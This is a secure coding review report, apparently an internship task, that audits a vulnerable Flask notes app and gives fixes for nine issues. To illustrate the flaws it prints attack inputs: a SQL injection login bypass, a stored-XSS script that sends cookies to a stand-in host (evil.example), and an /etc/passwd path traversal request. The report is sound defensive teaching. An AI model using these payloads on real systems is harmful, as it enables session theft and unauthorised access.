# Secure Coding Review Report

**CodeAlpha Cyber Security Internship — Task 3: Secure Coding Review**

- **Application audited:** `notes_app` — a small Flask-based notes/login web app
- **Language:** Python 3 (Flask, sqlite3)
- **Review method:** Manual code review + static analysis (Bandit)
- **File reviewed:** `vulnerable_app/app.py`
- **Fixed version:** `fixed_app/app.py`

---

## 1. Methodology

1. Read through the application line by line to understand data flow: where user
   input enters the system, and where it is used in queries, HTML output, file
   operations, or configuration.
2. Ran an automated static analysis tool (**Bandit**, a Python security linter)
   to catch common issues and cross-check the manual findings.
3. Classified each finding by **severity** (Critical / High / Medium / Low) using
   likelihood and impact.
4. Produced remediated code for each issue (`fixed_app/app.py`).

Run the static analyzer yourself:
```bash
pip install bandit --break-system-packages
bandit -r vulnerable_app/app.py
```

---

## 2. Findings Summary

| # | Finding | Severity | OWASP Category |
|---|---------|----------|-----------------|
| 1 | SQL Injection in login query | Critical | A03:2021 – Injection |
| 2 | SQL Injection in notes insert | Critical | A03:2021 – Injection |
| 3 | Stored Cross-Site Scripting (XSS) | High | A03:2021 – Injection |
| 4 | Weak password hashing (unsalted MD5) | High | A02:2021 – Cryptographic Failures |
| 5 | Hardcoded, weak secret key | High | A02:2021 – Cryptographic Failures |
| 6 | Path traversal in `/download` | High | A01:2021 – Broken Access Control |
| 7 | Debug mode enabled in production code | Medium | A05:2021 – Security Misconfiguration |
| 8 | Verbose error message leaks internal SQL | Medium | A09:2021 – Logging & Monitoring Failures |
| 9 | Bound to `0.0.0.0` with no rate limiting | Low | A05:2021 – Security Misconfiguration |

---

## 3. Detailed Findings & Remediation

### Finding 1 & 2 — SQL Injection (Critical)
**Location:** `login()` and `notes()`

**Issue:** User-supplied `username`, `password`, and `content` values are inserted
directly into SQL strings using f-strings:
```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{pw_hash}'"
```
An attacker could submit a username like `' OR '1'='1` to bypass authentication
entirely, or inject further SQL to read/modify arbitrary data.

**Fix:** Use parameterized queries so the database driver handles escaping:
```python
user = conn.execute(
    "SELECT * FROM users WHERE username = ? AND password = ?",
    (username, pw_hash)
).fetchone()
```

---

### Finding 3 — Stored XSS (High)
**Location:** `notes()` rendering user content

**Issue:** Note content is concatenated directly into HTML and rendered with
`render_template_string`, with no escaping:
```python
notes_html = "".join(f"<li>{n['content']}</li>" for n in notes_rows)
```
A user could store `<script>document.location='https://evil.example/?c='+document.cookie</script>`
as a note, which would execute in any browser that later views the notes page.

**Fix:** Use Jinja2 templates with autoescaping instead of manual string building
(Flask's `render_template` autoescapes by default), or explicitly escape with
`markupsafe.escape()`:
```python
from markupsafe import escape
notes_html = "".join(f"<li>{escape(n['content'])}</li>" for n in notes_rows)
```

---

### Finding 4 — Weak Password Hashing (High)
**Location:** `init_db()`, `login()`

**Issue:** Passwords are hashed with plain MD5 and no salt. MD5 is fast and
crackable via rainbow tables / GPU brute force.

**Fix:** Use a slow, salted hashing algorithm designed for passwords, e.g.
`werkzeug.security` (already a Flask dependency) or `bcrypt`:
```python
from werkzeug.security import generate_password_hash, check_password_hash

# storing:
password_hash = generate_password_hash(password)

# verifying:
check_password_hash(stored_hash, password)
```

---

### Finding 5 — Hardcoded, Weak Secret Key (High)
**Location:** `app.secret_key = "dev12345"`

**Issue:** The Flask session-signing key is hardcoded and predictable. Anyone
with source access (or who guesses it) can forge session cookies.

**Fix:** Load the secret from an environment variable, generated randomly and
kept out of source control:
```python
import os
app.secret_key = os.environ["FLASK_SECRET_KEY"]  # set via env var, never committed
```

---

### Finding 6 — Path Traversal (High)
**Location:** `/download` route

**Issue:** The `file` query parameter is passed straight to `open()`. A request
like `/download?file=../../etc/passwd` could read arbitrary files on the server.

**Fix:** Restrict downloads to a fixed, whitelisted directory and reject any
path that escapes it:
```python
import os
from flask import abort

SAFE_DIR = os.path.abspath("downloads")

@app.route("/download")
def download():
    filename = request.args.get("file", "readme.txt")
    full_path = os.path.abspath(os.path.join(SAFE_DIR, filename))
    if not full_path.startswith(SAFE_DIR + os.sep):
        abort(403)
    with open(full_path, "r") as f:
        return f.read()
```

---

### Finding 7 — Debug Mode Enabled (Medium)
**Location:** `app.config["DEBUG"] = True`, `app.run(..., debug=True)`

**Issue:** Flask's debug mode exposes an interactive debugger in the browser on
unhandled exceptions, which allows arbitrary code execution if reachable
externally.

**Fix:** Never enable debug mode outside local development, and control it via
environment variable defaulting to `False`:
```python
app.run(host="127.0.0.1", debug=os.environ.get("FLASK_DEBUG", "false") == "true")
```

---

### Finding 8 — Verbose Error Disclosure (Medium)
**Location:** `login()` failure branch

**Issue:** On failed login, the app echoes the raw SQL query back to the user,
leaking table/column names and confirming the injection point.

**Fix:** Return a generic error message and log details server-side only:
```python
app.logger.warning("Failed login attempt for username=%s", username)
return "Invalid username or password", 401
```

---

### Finding 9 — Insecure Network Binding (Low)
**Location:** `app.run(host="0.0.0.0", ...)`

**Issue:** Binding to all interfaces exposes the dev server beyond localhost;
combined with no rate limiting, it's an easy brute-force target.

**Fix:** Bind to `127.0.0.1` for local development, put a real WSGI server
(e.g. gunicorn) behind a reverse proxy for production, and add rate limiting
(e.g. `Flask-Limiter`) on the login route.

---

## 4. Recommendations Going Forward

- **Parameterize all database queries** — never build SQL with string
  formatting/concatenation.
- **Escape all output** rendered into HTML; prefer template engines with
  autoescaping over manual string building.
- **Hash passwords with a slow, salted algorithm** (bcrypt/argon2/Werkzeug's
  helpers), never fast general-purpose hashes like MD5/SHA1.
- **Keep secrets out of source code** — load from environment variables or a
  secrets manager.
- **Validate and whitelist file paths** for any user-influenced file access.
- **Disable debug mode** and verbose error output in anything beyond local dev.
- **Run static analysis (Bandit, Semgrep) in CI** so these classes of bugs are
  caught automatically on every commit.

## 5. Conclusion

The reviewed application contained 9 security issues spanning injection,
cryptographic, access control, and configuration weaknesses — several of them
critical (full authentication bypass and data exfiltration via SQL injection).
All findings have been remediated in `fixed_app/app.py`. Run Bandit against
both versions yourself to confirm (see Section 1) — the vulnerable version
should flag hardcoded passwords/secrets, SQL string-building, and the
`0.0.0.0` bind, while the fixed version should come back clean of those
findings.
